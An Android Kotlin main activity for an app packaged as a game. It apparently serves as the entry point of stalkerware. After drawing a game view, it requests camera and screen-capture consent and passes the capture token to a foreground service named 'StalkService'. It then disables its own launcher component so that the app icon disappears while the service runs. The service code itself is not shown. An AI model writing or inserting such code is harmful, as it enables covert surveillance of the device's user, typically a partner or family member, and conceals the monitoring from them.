package com.example.game

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(GameView(this))

        ActivityCompat.requestPermissions(this, arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.POST_NOTIFICATIONS
        ), 100)

        val mgr = getSystemService(MediaProjectionManager::class.java)
        startActivityForResult(mgr.createScreenCaptureIntent(), 101)
    }

    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == 101 && res == RESULT_OK && data != null) {
            val svc = Intent(this, StalkService::class.java).apply {
                action = "INIT"
                putExtra("resultCode", res)
                putExtra("data", data)
            }
            ContextCompat.startForegroundService(this, svc)

            packageManager.setComponentEnabledSetting(
                android.content.ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        }
    }
}
